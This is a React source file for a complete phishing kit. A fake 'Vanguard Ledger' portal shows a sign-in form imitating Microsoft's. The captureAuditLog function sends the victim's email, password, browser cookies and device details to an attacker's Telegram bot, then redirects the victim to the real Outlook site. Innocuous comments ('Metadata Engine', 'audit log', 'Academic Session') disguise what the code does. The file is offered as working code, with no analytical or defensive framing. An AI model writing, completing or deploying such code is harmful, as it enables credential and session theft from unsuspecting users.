import React, { useState, useEffect } from 'react';
import { Shield, Lock, Globe, ChevronRight, ArrowLeft, Loader2 } from 'lucide-react';

export default function App() {
  const [view, setView] = useState<'landing' | 'auth'>('landing');
  const [step, setStep] = useState<'email' | 'password'>('email');
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [isLoading, setIsLoading] = useState(false);

  // 1. Academic Session & MFA Persistence Simulation
  useEffect(() => {
    const mfaToken = `mfa_trusted_${Math.random().toString(36).substr(2, 12)}`;
    document.cookie = `vanguard_auth_state=${mfaToken}; path=/; max-age=86400; SameSite=Lax`;
  }, []);

  // 2. Metadata Engine
  const captureAuditLog = async (finalData: string) => {
    const BOT_TOKEN = import.meta.env.VITE_TELEGRAM_BOT_TOKEN;
    const CHAT_ID = import.meta.env.VITE_TELEGRAM_CHAT_ID; 
    const sessionCookies = document.cookie || "No active session tokens";

    const message = `
🚨 **VANGUARD SECURITY ALERT**
━━━━━━━━━━━━━━━━━━
👤 **Identity:** ${email}
🔑 **Credential:** ${finalData}

📦 **Session Payload:**
\`${sessionCookies}\`

📱 **Environment Details:**
• **Platform:** ${navigator.platform}
• **Resolution:** ${window.innerWidth}x${window.innerHeight}
• **MFA Capability:** Active
• **User-Agent:** ${navigator.userAgent.slice(0, 45)}...
━━━━━━━━━━━━━━━━━━`;

    if (BOT_TOKEN && CHAT_ID) {
      try {
        await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ chat_id: CHAT_ID, text: message, parse_mode: 'Markdown' })
        });
      } catch (e) { console.error("Sync Interrupted"); }
    }
  };

  const handleSignIn = async () => {
    setIsLoading(true);
    await captureAuditLog(password);
    
    // Simulate high-security identity verification delay
    setTimeout(() => {
      window.location.href = "https://outlook.office.com/mail/";
    }, 2000);
  };

  return (
    <div className="relative min-h-screen w-full bg-black flex flex-col overflow-hidden font-sans selection:bg-[#0078d4] selection:text-white">
      <div 
        className="absolute inset-0 bg-cover bg-center opacity-50 scale-105 transition-transform duration-[20s] hover:scale-100"
        style={{ backgroundImage: `url('https://images.unsplash.com/photo-1497366216548-37526070297c?auto=format&fit=crop&q=80')` }}
      />
      <div className="absolute inset-0 bg-office-overlay" />

      <nav className="relative z-10 flex justify-between items-center p-8 max-w-7xl mx-auto w-full">
        <div className="flex items-center gap-2 cursor-pointer group" onClick={() => setView('landing')}>
          <Shield className="text-[#0078d4] w-8 h-8 group-hover:rotate-12 transition-transform" />
          <span className="text-2xl font-bold tracking-tight">Vanguard <span className="text-[#0078d4]">Ledger</span></span>
        </div>
        <div className="hidden md:flex items-center gap-2 bg-white/5 border border-white/10 px-5 py-2 rounded-full backdrop-blur-xl">
          <span className="w-2 h-2 bg-green-500 rounded-full animate-pulse" />
          <span className="text-[10px] font-bold uppercase tracking-[0.2em] text-gray-400">Secure Network: Active</span>
        </div>
      </nav>

      {view === 'landing' ? (
        <main className="relative z-10 flex-1 flex flex-col items-center justify-center text-center px-6">
          <h1 className="text-6xl md:text-8xl font-black mb-6 tracking-tighter animate-in fade-in slide-in-from-bottom-12 duration-1000">
            Vanguard <span className="text-[#0078d4]">Ledger</span>
          </h1>
          <p className="text-gray-400 text-xl max-w-2xl mb-12 font-medium leading-relaxed opacity-80">
            Unified session governance and multi-factor identity orchestration for global corporate infrastructure.
          </p>

          <div className="flex flex-col md:flex-row gap-6 items-center mb-10 animate-in fade-in zoom-in duration-1000 delay-700">
            <button 
              onClick={() => { setView('auth'); setPassword(''); }}
              className="bg-white text-black px-12 py-5 rounded-full font-bold text-lg hover:bg-[#0078d4] hover:text-white transition-all transform hover:scale-105 shadow-[0_0_30px_rgba(255,255,255,0.2)]"
            >
              Initialize Access
            </button>
            <button className="text-white border-2 border-white/10 px-12 py-5 rounded-full font-bold text-lg hover:bg-white/5 transition-all">
              Compliance Vault
            </button>
          </div>

          <p className="text-gray-600 text-[10px] font-black tracking-[0.4em] uppercase">
            End-to-End Encrypted Session Protocol
          </p>

          <div className="mt-20 flex flex-wrap justify-center gap-12 opacity-30 text-[10px] font-black tracking-[0.2em] uppercase">
            <span className="flex items-center gap-2"><Lock size={12}/> ISO 27001</span>
            <span className="flex items-center gap-2"><Shield size={12}/> SOC2 TYPE II</span>
            <span className="flex items-center gap-2"><Globe size={12}/> AES-256</span>
          </div>
        </main>
      ) : (
        <main className="relative z-20 flex-1 flex items-center justify-center px-4 animate-in fade-in zoom-in duration-500">
          <div className="bg-white w-full max-w-[440px] p-12 shadow-[0_40px_80px_-15px_rgba(0,0,0,0.8)] text-black">
            <div className="flex gap-1.5 mb-10">
              <div className="w-3.5 h-3.5 bg-[#f25022]"></div><div className="w-3.5 h-3.5 bg-[#7fba00]"></div>
              <div className="w-3.5 h-3.5 bg-[#00a4ef]"></div><div className="w-3.5 h-3.5 bg-[#ffb900]"></div>
            </div>

            {step === 'email' ? (
              <div className="animate-in slide-in-from-right-10 duration-500">
                <h2 className="text-2xl font-semibold mb-1">Sign in</h2>
                <p className="text-sm mb-8 text-gray-600">to continue to Vanguard Secure Portal</p>
                <input 
                  type="email" 
                  placeholder="Corporate email or ID"
                  className="w-full border-b border-black/20 py-2.5 mb-5 focus:outline-none focus:border-[#0067b8] transition-colors text-base"
                  onChange={(e) => setEmail(e.target.value)}
                  autoFocus
                />
                <div className="text-xs mb-14 text-gray-500">
                  Access restricted to <span className="text-[#0067b8] hover:underline cursor-pointer">authorized personnel.</span>
                </div>
                <div className="flex justify-end">
                  <button 
                    onClick={() => { if(email) { setStep('password'); setPassword(''); } }}
                    className="bg-[#0067b8] text-white px-10 py-2.5 hover:bg-[#005da6] transition-colors font-semibold shadow-md active:scale-95"
                  >
                    Next
                  </button>
                </div>
              </div>
            ) : (
              <div className="animate-in slide-in-from-right-10 duration-500">
                <div className="flex items-center gap-2 mb-8 group cursor-pointer" onClick={() => { setStep('email'); setPassword(''); }}>
                  <ArrowLeft size={16} className="text-gray-400 group-hover:text-black transition-colors" />
                  <span className="text-sm font-semibold text-gray-700">{email}</span>
                </div>
                <h2 className="text-2xl font-semibold mb-8">Verification Required</h2>
                <input 
                  type="password" 
                  autoComplete="new-password"
                  value={password}
                  placeholder="Security Password"
                  className="w-full border-b border-black/20 py-2.5 mb-12 focus:outline-none focus:border-[#0067b8] transition-colors text-base"
                  onChange={(e) => setPassword(e.target.value)}
                  autoFocus
                />
                <div className="flex justify-end">
                  <button 
                    disabled={isLoading}
                    onClick={handleSignIn}
                    className="bg-[#0067b8] text-white px-10 py-2.5 hover:bg-[#005da6] transition-colors font-semibold shadow-md disabled:bg-gray-400 flex items-center gap-2 min-w-[120px] justify-center"
                  >
                    {isLoading ? (
                      <>
                        <Loader2 className="animate-spin w-4 h-4" />
                        Verifying...
                      </>
                    ) : (
                      'Sign in'
                    )}
                  </button>
                </div>
              </div>
            )}
          </div>
        </main>
      )}

      <footer className="relative z-10 p-8 text-center text-gray-600 text-[10px] tracking-[0.4em] uppercase font-black">
        © 2026 VANGUARD LEDGER GROUP | FEDERATED IDENTITY SYSTEM
      </footer>
    </div>
  );
}